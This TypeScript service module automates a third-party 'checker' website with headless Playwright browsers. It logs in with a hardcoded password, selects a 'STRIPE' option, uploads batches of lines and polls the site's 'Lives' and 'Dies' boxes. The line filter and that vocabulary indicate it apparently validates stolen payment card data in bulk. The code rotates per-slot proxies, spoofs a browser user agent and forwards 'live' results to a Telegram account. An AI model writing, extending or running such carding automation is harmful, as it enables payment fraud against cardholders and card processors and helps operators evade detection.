/**
 * Checker Service — runs up to 4 parallel Playwright sessions against
 * cyb0xcc.vercel.app, each with its own proxy.  Lives are forwarded to
 * Telegram Saved Messages and stored in the DB.
 */

import { chromium, Browser, BrowserContext } from "playwright";
import { db } from "@workspace/db";
import {
  checkerSlotsTable,
  checkerSessionsTable,
  batchesTable,
  batchLinesTable,
  telegramSessionsTable,
} from "@workspace/db";
import { eq, desc } from "drizzle-orm";
import { TelegramClient } from "telegram";
import { StringSession } from "telegram/sessions/index.js";
import { logger } from "./logger.js";
import { getApiCredentials, decryptSession } from "./pipelineService.js";

// ── Constants ──────────────────────────────────────────────────────────────
const SITE_URL   = "https://cyb0xcc.vercel.app";
const SITE_PASS  = "CYB0X2026";
const MAX_SLOTS  = 4;
const POLL_MS    = 2_000;   // how often to poll Lives/Dies/Errors boxes

// ── Types ──────────────────────────────────────────────────────────────────

export interface SlotState {
  slotId: number;
  name: string;
  status: "idle" | "running" | "error" | "stopping";
  proxyServer: string | null;
  proxyUsername: string | null;
  currentBatchId: number | null;
  currentSessionId: number | null;
  lives: number;
  dies: number;
  unknown: number;
  checked: number;
  total: number;
  error: string | null;
  startedAt: number | null;
}

interface QueuedBatch {
  batchId: number;
  lines: string[];
}

// ── In-memory state ────────────────────────────────────────────────────────

const slots: Map<number, SlotState> = new Map();
const queue: QueuedBatch[] = [];
let browser: Browser | null = null;
let browserLaunching = false;

function defaultSlot(slotId: number): SlotState {
  return {
    slotId,
    name: `Worker ${slotId}`,
    status: "idle",
    proxyServer: null,
    proxyUsername: null,
    currentBatchId: null,
    currentSessionId: null,
    lives: 0,
    dies: 0,
    unknown: 0,
    checked: 0,
    total: 0,
    error: null,
    startedAt: null,
  };
}

for (let i = 1; i <= MAX_SLOTS; i++) {
  slots.set(i, defaultSlot(i));
}

// ── Browser management ─────────────────────────────────────────────────────

async function ensureBrowser(): Promise<Browser> {
  if (browser && browser.isConnected()) return browser;
  if (browserLaunching) {
    const deadline = Date.now() + 30_000;
    while (browserLaunching && Date.now() < deadline) {
      await sleep(500);
    }
    if (browser && browser.isConnected()) return browser;
    throw new Error("Browser launch timed out");
  }

  // Point Playwright to the pre-downloaded Chromium in the Replit cache
  if (!process.env["PLAYWRIGHT_BROWSERS_PATH"]) {
    process.env["PLAYWRIGHT_BROWSERS_PATH"] = "/home/runner/.cache/ms-playwright";
  }

  browserLaunching = true;
  try {
    browser = await chromium.launch({
      headless: true,
      args: [
        "--no-sandbox",
        "--disable-setuid-sandbox",
        "--disable-dev-shm-usage",
        "--disable-gpu",
        "--single-process",
      ],
    });
    logger.info("Checker: Chromium browser launched");
    return browser;
  } finally {
    browserLaunching = false;
  }
}

function sleep(ms: number) {
  return new Promise<void>((r) => setTimeout(r, ms));
}

// ── Core automation ────────────────────────────────────────────────────────

/**
 * Run a full check session for one batch of lines on one slot.
 * Returns when the checker finishes or is stopped.
 */
async function runCheckerSession(
  slotId: number,
  sessionId: number,
  lines: string[],
  proxyServer: string | null,
  proxyUsername: string | null,
  proxyPassword: string | null,
): Promise<void> {
  const slot = slots.get(slotId)!;

  const b = await ensureBrowser();

  const contextOptions: Parameters<Browser["newContext"]>[0] = {
    userAgent:
      "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 Chrome/120.0.0.0 Safari/537.36",
  };
  if (proxyServer) {
    contextOptions.proxy = {
      server: proxyServer,
      ...(proxyUsername ? { username: proxyUsername } : {}),
      ...(proxyPassword ? { password: proxyPassword } : {}),
    };
  }

  const ctx = await b.newContext(contextOptions);
  const page = await ctx.newPage();

  // Track lives we've already sent so we don't double-send
  const sentLives = new Set<string>();

  try {
    // ── Step 1: Login ──────────────────────────────────────────────────────
    logger.info({ slotId, sessionId }, "Checker: navigating to site");
    await page.goto(SITE_URL, { waitUntil: "networkidle", timeout: 30_000 });

    // Fill password and unlock
    await page.fill('input[type="password"], input[placeholder*="Password" i], input[placeholder*="password" i]', SITE_PASS);
    await page.click('button:has-text("UNLOCK"), button:has-text("Unlock"), button:has-text("unlock")');
    await page.waitForLoadState("networkidle", { timeout: 15_000 });

    logger.info({ slotId }, "Checker: logged in");

    // ── Step 2: Click STRIPE option ────────────────────────────────────────
    // "Second option in first row right side" → text STRIPE
    await page.waitForSelector(':is(button, div, a):has-text("STRIPE")', { timeout: 15_000 });
    await page.click(':is(button, div, a):has-text("STRIPE")');
    await page.waitForLoadState("networkidle", { timeout: 10_000 });

    logger.info({ slotId }, "Checker: STRIPE option clicked");

    // ── Step 3: Upload content ─────────────────────────────────────────────
    // Prefer file import over paste if a file input is available
    const fileInput = page.locator('input[type="file"]').first();
    const hasFileInput = await fileInput.count() > 0;

    const content = lines.join("\n");

    if (hasFileInput) {
      await fileInput.setInputFiles({
        name: `checker_${sessionId}.txt`,
        mimeType: "text/plain",
        buffer: Buffer.from(content),
      });
      logger.info({ slotId, lines: lines.length }, "Checker: file uploaded");
    } else {
      // Paste into textarea
      const textarea = page.locator("textarea").first();
      await textarea.fill(content);
      logger.info({ slotId, lines: lines.length }, "Checker: content pasted");
    }

    // ── Step 4: Start checking ─────────────────────────────────────────────
    await page.click(':is(button):has-text("Start"), :is(button):has-text("CHECK"), :is(button):has-text("Start Checking")');
    logger.info({ slotId }, "Checker: started");

    // Update session start time
    await db
      .update(checkerSessionsTable)
      .set({ status: "running", startedAt: new Date(), totalCount: lines.length })
      .where(eq(checkerSessionsTable.id, sessionId));

    slot.total   = lines.length;
    slot.checked = 0;
    slot.lives   = 0;
    slot.dies    = 0;
    slot.unknown = 0;

    // ── Step 5: Poll results ───────────────────────────────────────────────
    while (slot.status === "running") {
      await sleep(POLL_MS);

      if (page.isClosed()) {
        throw new Error("Page was closed unexpectedly");
      }

      // Read the three result boxes
      const livesText   = await getBoxText(page, "live", "Live", "Lives");
      const diesText    = await getBoxText(page, "die", "Dead", "Dies", "Die");
      const unknownText = await getBoxText(page, "unknown", "Error", "Unknown");

      const livesLines   = parseBoxLines(livesText);
      const diesLines    = parseBoxLines(diesText);
      const unknownLines = parseBoxLines(unknownText);

      slot.lives   = livesLines.length;
      slot.dies    = diesLines.length;
      slot.unknown = unknownLines.length;
      slot.checked = slot.lives + slot.dies + slot.unknown;

      // Send any new lives to Telegram Saved Messages
      const newLives = livesLines.filter((l) => !sentLives.has(l));
      if (newLives.length > 0) {
        for (const l of newLives) sentLives.add(l);
        await sendLivesToSavedMessages(newLives, slotId, sessionId);
      }

      // Persist stats to DB
      await db.update(checkerSessionsTable).set({
        livesCount:   slot.lives,
        diesCount:    slot.dies,
        unknownCount: slot.unknown,
        checkedCount: slot.checked,
        livesData:    JSON.stringify([...sentLives]),
      }).where(eq(checkerSessionsTable.id, sessionId));

      // Check if checker finished (button text changes or no more progress)
      const isDone = await isCheckerDone(page);
      if (isDone) {
        logger.info({ slotId, lives: slot.lives, dies: slot.dies }, "Checker: done");
        break;
      }
    }

    // ── Step 6: Finalize session ───────────────────────────────────────────
    await db.update(checkerSessionsTable).set({
      status: "done",
      completedAt: new Date(),
      livesCount:   slot.lives,
      diesCount:    slot.dies,
      unknownCount: slot.unknown,
      checkedCount: slot.checked,
      livesData:    JSON.stringify([...sentLives]),
    }).where(eq(checkerSessionsTable.id, sessionId));

  } catch (err) {
    const msg = String(err);
    logger.error({ err, slotId, sessionId }, "Checker session failed");
    slot.error = msg;

    await db.update(checkerSessionsTable).set({
      status: "error",
      completedAt: new Date(),
      errorMessage: msg,
    }).where(eq(checkerSessionsTable.id, sessionId));

    throw err;
  } finally {
    try { await ctx.close(); } catch { /* ignore */ }

    // Reset slot state
    const prev = slots.get(slotId);
    if (prev) {
      slots.set(slotId, {
        ...prev,
        status: "idle",
        currentBatchId: null,
        currentSessionId: null,
        startedAt: null,
        error: prev.error ?? null,
      });
    }

    // Drain queue
    setTimeout(() => drainQueue(), 500);
  }
}

// ── Helpers ────────────────────────────────────────────────────────────────

/** Try multiple text selectors to read a result box. */
async function getBoxText(page: any, ...keywords: string[]): Promise<string> {
  for (const kw of keywords) {
    try {
      // Look for a container whose heading/label matches the keyword
      const selector = [
        `[class*="live" i] textarea, [class*="live" i] pre, [id*="live" i]`,
        `div:has(> :is(h2,h3,h4,span,label):has-text("${kw}")) textarea`,
        `div:has(> :is(h2,h3,h4,span,label):has-text("${kw}")) pre`,
        `div:has(> :is(h2,h3,h4,span,label):has-text("${kw}")) div[class*="result"]`,
      ].join(", ");

      const el = page.locator(selector).first();
      if (await el.count() > 0) {
        const t = await el.textContent({ timeout: 2_000 });
        if (t?.trim()) return t.trim();
      }

      // Fallback: look for textarea/pre next to heading with keyword
      const heading = page.getByText(new RegExp(kw, "i")).first();
      if (await heading.count() > 0) {
        const parent = heading.locator("xpath=ancestor::div[1]");
        const area   = parent.locator("textarea, pre, [contenteditable]").first();
        if (await area.count() > 0) {
          const t = await area.textContent({ timeout: 2_000 });
          if (t?.trim()) return t.trim();
        }
      }
    } catch { /* try next keyword */ }
  }
  return "";
}

/** Parse newline-separated non-empty lines from a box. */
function parseBoxLines(text: string): string[] {
  return text
    .split("\n")
    .map((l) => l.trim())
    .filter((l) => l.length > 0 && /[\d|@]/.test(l));
}

/** Returns true when the checker has finished processing all entries. */
async function isCheckerDone(page: any): Promise<boolean> {
  try {
    // Common patterns: button becomes "Done" / "Finished" / progress = 100%
    const done = await page.locator(':is(button):has-text("Done"), :is(button):has-text("Finished"), [class*="done" i], [class*="complete" i]').count();
    if (done > 0) return true;

    // Check if a progress indicator shows 100%
    const prog = await page.locator('[class*="progress" i]').first().textContent({ timeout: 1_000 }).catch(() => "");
    if (/100\s*%/.test(prog ?? "")) return true;
  } catch { /* ignore */ }
  return false;
}

/** Send lives to Telegram Saved Messages ("me"). */
async function sendLivesToSavedMessages(lives: string[], slotId: number, sessionId: number): Promise<void> {
  try {
    const [session] = await db
      .select()
      .from(telegramSessionsTable)
      .orderBy(desc(telegramSessionsTable.id))
      .limit(1);
    if (!session) {
      logger.warn("Checker: no Telegram session — cannot send lives");
      return;
    }

    const { apiId, apiHash } = getApiCredentials();
    const plain = decryptSession(session.sessionString);
    const client = new TelegramClient(new StringSession(plain), apiId, apiHash, {
      connectionRetries: 3,
    });
    await client.connect();
    try {
      const text = `🟢 LIVES (Slot ${slotId} · Session #${sessionId})\n\n${lives.join("\n")}`;
      await (client as any).sendMessage("me", { message: text });
      logger.info({ slotId, count: lives.length }, "Checker: lives sent to Saved Messages");
    } finally {
      await client.disconnect().catch(() => {});
    }
  } catch (err) {
    logger.error({ err }, "Checker: failed to send lives to Saved Messages");
  }
}

// ── Queue management ───────────────────────────────────────────────────────

function findIdleSlot(): number | null {
  for (const [id, s] of slots) {
    if (s.status === "idle") return id;
  }
  return null;
}

async function drainQueue(): Promise<void> {
  while (queue.length > 0) {
    const slotId = findIdleSlot();
    if (slotId === null) break; // no idle slot

    const item = queue.shift()!;
    await assignToSlot(slotId, item);
  }
}

async function assignToSlot(slotId: number, item: QueuedBatch): Promise<void> {
  const slot = slots.get(slotId)!;

  // Load proxy config from DB
  const [cfg] = await db
    .select()
    .from(checkerSlotsTable)
    .where(eq(checkerSlotsTable.slotId, slotId))
    .limit(1);

  // Create session record
  const [sess] = await db
    .insert(checkerSessionsTable)
    .values({
      slotId,
      batchId: item.batchId ?? null,
      status: "pending",
      totalCount: item.lines.length,
    })
    .returning();

  // Update slot state
  slots.set(slotId, {
    ...slot,
    status: "running",
    currentBatchId: item.batchId,
    currentSessionId: sess!.id,
    startedAt: Date.now(),
    lives: 0,
    dies: 0,
    unknown: 0,
    checked: 0,
    total: item.lines.length,
    error: null,
  });

  logger.info({ slotId, sessionId: sess!.id, lines: item.lines.length }, "Checker: slot assigned");

  // Run in background
  void runCheckerSession(
    slotId,
    sess!.id,
    item.lines,
    cfg?.proxyServer ?? null,
    cfg?.proxyUsername ?? null,
    cfg?.proxyPassword ?? null,
  ).catch((err) => {
    logger.error({ err, slotId }, "Checker: runCheckerSession failed");
  });
}

// ── Public API ─────────────────────────────────────────────────────────────

/** Queue a batch (by batchId) for checking. */
export async function queueBatchForChecking(batchId: number): Promise<void> {
  const lines = await db
    .select()
    .from(batchLinesTable)
    .where(eq(batchLinesTable.batchId, batchId))
    .orderBy(batchLinesTable.sortOrder);

  if (lines.length === 0) throw new Error("Batch has no lines");

  queue.push({ batchId, lines: lines.map((l) => l.content) });
  await drainQueue();
}

/** Queue raw lines (no batch ID). */
export async function queueLinesForChecking(lines: string[]): Promise<void> {
  if (lines.length === 0) throw new Error("No lines provided");
  queue.push({ batchId: 0, lines });
  await drainQueue();
}

/** Stop a running slot gracefully. */
export function stopSlot(slotId: number): void {
  const slot = slots.get(slotId);
  if (slot && slot.status === "running") {
    slots.set(slotId, { ...slot, status: "stopping" });
  }
}

/** Get live status of all slots + queue length. */
export function getCheckerStatus(): { slots: SlotState[]; queueLength: number } {
  return {
    slots: [...slots.values()].sort((a, b) => a.slotId - b.slotId),
    queueLength: queue.length,
  };
}

/** Update proxy config for a slot (persisted to DB). */
export async function updateSlotProxy(
  slotId: number,
  proxyServer: string | null,
  proxyUsername: string | null,
  proxyPassword: string | null,
  name?: string,
): Promise<void> {
  const existing = await db
    .select()
    .from(checkerSlotsTable)
    .where(eq(checkerSlotsTable.slotId, slotId))
    .limit(1);

  if (existing.length > 0) {
    await db.update(checkerSlotsTable).set({
      proxyServer,
      proxyUsername,
      proxyPassword,
      ...(name ? { name } : {}),
      updatedAt: new Date(),
    }).where(eq(checkerSlotsTable.slotId, slotId));
  } else {
    await db.insert(checkerSlotsTable).values({
      slotId,
      name: name ?? `Worker ${slotId}`,
      proxyServer,
      proxyUsername,
      proxyPassword,
    });
  }

  // Update in-memory slot name + proxy
  const s = slots.get(slotId);
  if (s) {
    slots.set(slotId, {
      ...s,
      proxyServer,
      proxyUsername,
      ...(name ? { name } : {}),
    });
  }
}

/** Load slot configs from DB on startup. */
export async function initCheckerSlots(): Promise<void> {
  try {
    const configs = await db.select().from(checkerSlotsTable);
    for (const cfg of configs) {
      const s = slots.get(cfg.slotId);
      if (s) {
        slots.set(cfg.slotId, {
          ...s,
          name: cfg.name,
          proxyServer: cfg.proxyServer ?? null,
          proxyUsername: cfg.proxyUsername ?? null,
        });
      }
    }
    logger.info({ count: configs.length }, "Checker: slot configs loaded");
  } catch (err) {
    logger.warn({ err }, "Checker: failed to load slot configs (non-fatal)");
  }
}

/** Recent checker sessions from DB. */
export async function getCheckerSessions(limit = 20) {
  return db
    .select()
    .from(checkerSessionsTable)
    .orderBy(desc(checkerSessionsTable.createdAt))
    .limit(limit);
}

/** Shut down the shared browser (call on process exit). */
export async function shutdownChecker(): Promise<void> {
  if (browser) {
    await browser.close().catch(() => {});
    browser = null;
  }
}
